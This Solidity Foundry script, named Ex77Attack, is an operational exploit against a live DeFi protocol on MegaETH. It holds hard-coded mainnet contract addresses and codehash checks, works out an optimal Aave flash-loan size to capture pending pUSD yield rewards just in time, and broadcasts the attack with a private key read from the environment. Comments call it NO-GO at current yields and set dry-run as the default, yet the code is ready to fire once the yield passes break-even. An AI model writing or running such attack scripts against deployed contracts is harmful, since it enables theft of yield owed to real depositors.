// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Ex77Borrower} from "./Ex77Borrower.sol";

/// Minimal cheatcode interface (no forge-std dependency vendored).
interface Vm77 {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC2077 {
    function balanceOf(address) external view returns (uint256);
}

interface IPUSD77 {
    function pendingYieldAssets() external view returns (uint256);
    function eligibleSupply() external view returns (uint256);
    function isEffectivelyPaused() external view returns (bool);
    function migrationPending() external view returns (bool);
    function excluded(address) external view returns (bool);
}

interface IGame77 {
    function lastHarvest() external view returns (uint256);
    function harvestCooldown() external view returns (uint256);
}

/// @title EX-77 Chisino JIT yield-reward capture guard.
/// VERDICT: NO-GO at live state (pendingYieldAssets 3.470 pUSD vs flashloan break-even ~13.735 pUSD).
/// Default DRY_RUN=1 / PREFLIGHT_ONLY=1 performs read-only state + economics checks and sends nothing.
/// Broadcast requires DRY_RUN=0 and PRIVATE_KEY (env only); the guard reverts unless pending yield and
/// computed net both clear MIN_PENDING_YIELD / MIN_NET_USDM. Never put a key in a file.
contract Ex77Attack {
    Vm77 constant vm = Vm77(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant USDM     = 0xFAfDdbb3FC7688494971a79cc65DCa3EF82079E7;
    address constant PUSD     = 0x4fd02a1A80923cE1D7E70A8719421431Ea286941;
    address constant ADAPTER  = 0x99B09549CA6e0F082E449D341111290e50F5cdB2;
    address constant CTRL     = 0xe44ea66B1e1B60aeCb892384C632f407558f21AD;
    address constant GAME     = 0xe237cbd7a4A758250b0906EBf2BaBa8CDd88B7C6;
    address constant REWARD   = 0x30995ba1eFfEFd23d29d8D97410A0d4be080657b;
    address constant ATOKEN   = 0x5dF82810CB4B8f3e0Da3c031cCc9208ee9cF9500;
    address constant AAVE     = 0x7e324AbC5De01d112AfC03a584966ff199741C28;
    address constant VAULT    = 0x0C2336821E0769AD3e12Bb306992637197791589;
    address constant PRIZE    = 0xbc8582eb31fFd0202d241620c967f5914388888a;
    address constant FEEPOOL  = 0xB332b6D3579C24C1F1A789Bc232e135Dd1F4Bf0c;
    address constant SAFE     = 0x7ACFFA20dc59b17aDa1fb90952dD3Ae361E32726;

    bytes32 constant H_PUSD   = 0xa2d0beb9416362a88ab1e42dc2a62ac5f6348650788737457ff4ea414a474be8;
    bytes32 constant H_ADAPTER= 0x062c84592dcf51e9b85567a768607c121f550dc0e1a75d0dd85f4380cc0a6c85;
    bytes32 constant H_CTRL   = 0x8dced697a2e1cf117561dcd6809b48e195b0afa70c607be5ae30e7cee6ff6397;
    bytes32 constant H_GAME   = 0xd5499df2236a74992542ac4211ed1e69d0f94e584594edbfbcc5822f0ccc2677;
    bytes32 constant H_REWARD = 0xcc7d96d8e37da49868822bcef80ed228e531672e84efd499eb7f88d48e423559;
    bytes32 constant H_AAVE   = 0xd71f8762d173135aed83f08f16f3df6dfc320461c186fdb8dd1122afa4c4d0fc;

    uint256 constant FEE_BPS = 5; // Aave V3 FLASHLOAN_PREMIUM_TOTAL = 5 = 0.05%
    uint256 constant K_SPLIT = 499893881599056509; // historical feePool share / Y (1e18)
    uint256 constant TICKET = 3e18;

    event Preflight(
        uint256 pendingYieldAssets,
        uint256 eligibleSupply,
        uint256 flashAmount,
        int256 expectedNetUsdm,
        uint256 deployedAtBlock
    );

    function run() external {
        require(block.chainid == 4326, "EX77: chain-id must be 4326 (MegaETH)");
        require(keccak256(PUSD.code) == H_PUSD, "EX77: pUSD codehash changed");
        require(keccak256(ADAPTER.code) == H_ADAPTER, "EX77: adapter codehash changed");
        require(keccak256(CTRL.code) == H_CTRL, "EX77: controller codehash changed");
        require(keccak256(GAME.code) == H_GAME, "EX77: game codehash changed");
        require(keccak256(REWARD.code) == H_REWARD, "EX77: rewarder codehash changed");
        require(keccak256(AAVE.code) == H_AAVE, "EX77: Aave pool codehash changed");

        IPUSD77 pusd = IPUSD77(PUSD);
        require(!pusd.isEffectivelyPaused() && !pusd.migrationPending(), "EX77: pUSD paused/migrating");
        require(pusd.excluded(VAULT) && pusd.excluded(PRIZE) && pusd.excluded(FEEPOOL), "EX77: exclusion config changed");

        uint256 pending = pusd.pendingYieldAssets();
        uint256 eligible = pusd.eligibleSupply();
        uint256 lastHarvest = IGame77(GAME).lastHarvest();
        uint256 cooldown = IGame77(GAME).harvestCooldown();
        require(block.timestamp >= lastHarvest + cooldown, "EX77: harvest cooldown not elapsed");

        // Eligible supply at distribution = E + (X - 3) + 0.25 if Safe is eligible (ticket Safe fee remains eligible).
        uint256 safeCredit = pusd.excluded(SAFE) ? 0 : 0.25e18;
        uint256 A = eligible + safeCredit;
        uint256 P = (pending * K_SPLIT) / 1e18; // feePool share notified to rewarder
        require(P > 0 && A > 0, "EX77: zero pending/eligible");

        // Optimal flash amount: X = 3 + sqrt(P*A/f) - A, f=5/10000.
        uint256 zOpt = sqrt(P * A * 2000);
        uint256 z = zOpt > A ? zOpt - A : 0;
        uint256 amount = z + TICKET;
        uint256 amountOverride = vm.envOr("EX77_FLASH_AMOUNT", uint256(0));
        if (amountOverride != 0) {
            require(amountOverride > TICKET, "EX77: flash amount must exceed ticket cost");
            amount = amountOverride;
            z = amount - TICKET;
        }
        uint256 netReward = (P * z) / (A + z);
        uint256 fee = (amount * FEE_BPS) / 10_000;
        int256 expectedNet = int256(netReward) - int256(fee) - int256(TICKET);

        uint256 minPending = vm.envOr("EX77_MIN_PENDING_YIELD", uint256(13_735_000_000_000_000_000));
        uint256 minNet = vm.envOr("EX77_MIN_NET_USDM", uint256(5));
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        bool preflightOnly = vm.envOr("EX77_PREFLIGHT_ONLY", uint256(1)) != 0;
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));

        emit Preflight(pending, eligible, amount, expectedNet, block.number);

        if (preflightOnly) {
            // Read-only preflight; no transaction is signed or sent.
            return;
        }

        require(pending >= minPending, "EX77 NO-GO: pending yield below break-even guard");
        require(expectedNet >= int256(minNet * 1e18), "EX77 NO-GO: expected net below MIN_NET_USDM guard");
        require(amount < IERC2077(USDM).balanceOf(ATOKEN), "EX77: Aave USDm liquidity insufficient");

        if (dryRun) {
            new Ex77Borrower().attackFlash(amount);
        } else {
            require(pk != 0, "EX77: PRIVATE_KEY required for broadcast");
            vm.startBroadcast(pk);
            Ex77Borrower b = new Ex77Borrower();
            b.attackFlash(amount);
            vm.stopBroadcast();
        }
    }

    function sqrt(uint256 y) internal pure returns (uint256 z) {
        if (y > 3) {
            z = y;
            uint256 x = y / 2 + 1;
            while (x < z) {
                z = x;
                x = (y / x + x) / 2;
            }
        } else if (y != 0) {
            z = 1;
        }
    }
}
